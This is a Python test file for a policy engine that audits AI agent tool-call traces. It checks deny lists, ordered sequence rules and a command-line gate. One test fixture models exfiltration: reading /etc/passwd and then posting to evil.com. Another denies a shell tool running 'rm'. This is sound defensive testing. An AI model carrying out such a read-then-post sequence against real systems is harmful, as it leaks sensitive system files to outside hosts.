import json
import subprocess
import sys

from policy_ce_engine import Call, evaluate


def test_deny_tool_list():
    calls = [Call(1, "shell", action="rm"), Call(2, "file.read")]
    r = evaluate(calls, {"deny_tools": ["shell"]})
    assert len(r.denied) == 1 and r.denied[0].call_seq == 1
    assert "shell" in r.denied[0].reason


def test_sequence_detects_exfiltration():
    calls = [
        Call(1, "file.read", resource="/etc/passwd"),
        Call(2, "web.search", action="lookup"),
        Call(3, "net.post", resource="evil.com"),
    ]
    policy = {"sequences": [{
        "id": "EXFIL", "tools": ["file.read", "net.post"],
        "verdict": "deny", "severity": "high", "reason": "read then network post",
    }]}
    r = evaluate(calls, policy)
    exfil = next(d for d in r.decisions if d.rule == "EXFIL")
    assert exfil.verdict == "deny" and exfil.call_seq == 3
    assert "#1:file.read" in exfil.reason and "#3:net.post" in exfil.reason


def test_subsequence_must_be_ordered():
    calls = [Call(1, "net.post"), Call(2, "file.read")]
    policy = {"sequences": [{"id": "EXFIL", "tools": ["file.read", "net.post"]}]}
    r = evaluate(calls, policy)
    assert not any(d.rule == "EXFIL" for d in r.decisions)


def test_review_verdict_and_empty_note():
    calls = [Call(1, "file.read"), Call(2, "net.post")]
    policy = {"sequences": [{"id": "R", "tools": ["file.read", "net.post"], "verdict": "review"}]}
    r = evaluate(calls, policy)
    assert any(d.verdict == "review" for d in r.decisions)
    assert r.denied == []
    empty = evaluate([Call(1, "web.search")], {})
    assert any("not proof" in n for n in empty.notes)


def test_duplicate_tool_in_sequence():
    calls = [Call(1, "file.read"), Call(2, "file.read"), Call(3, "net.post")]
    policy = {"sequences": [{"id": "D", "tools": ["file.read", "file.read", "net.post"]}]}
    r = evaluate(calls, policy)
    assert any(d.rule == "D" for d in r.decisions)


def test_cli_formats_and_gate(tmp_path):
    t = tmp_path / "t.json"
    p = tmp_path / "p.json"
    t.write_text(json.dumps([{"tool": "shell"}, {"tool": "file.read"}]), encoding="utf-8")
    p.write_text(json.dumps({"deny_tools": ["shell"]}), encoding="utf-8")
    base = [sys.executable, "-m", "policy_ce_engine", "--trace", str(t), "--policy", str(p)]
    txt = subprocess.run(base + ["--format", "text"], capture_output=True, text=True, encoding="utf-8")
    js = subprocess.run(base + ["--format", "json"], capture_output=True, text=True, encoding="utf-8")
    gate = subprocess.run(base + ["--fail-on-deny"], capture_output=True, text=True, encoding="utf-8")
    assert txt.returncode == 0 and "DENY_TOOL" in txt.stdout
    data = json.loads(js.stdout)
    assert data["denied_count"] == 1
    assert gate.returncode == 1

def test_missing_or_invalid_input_exits_two(tmp_path):
    from policy_ce_engine.__main__ import main
    assert main(['--trace', str(tmp_path / 'missing-input'), '--policy', str(tmp_path / 'missing-input')]) == 2
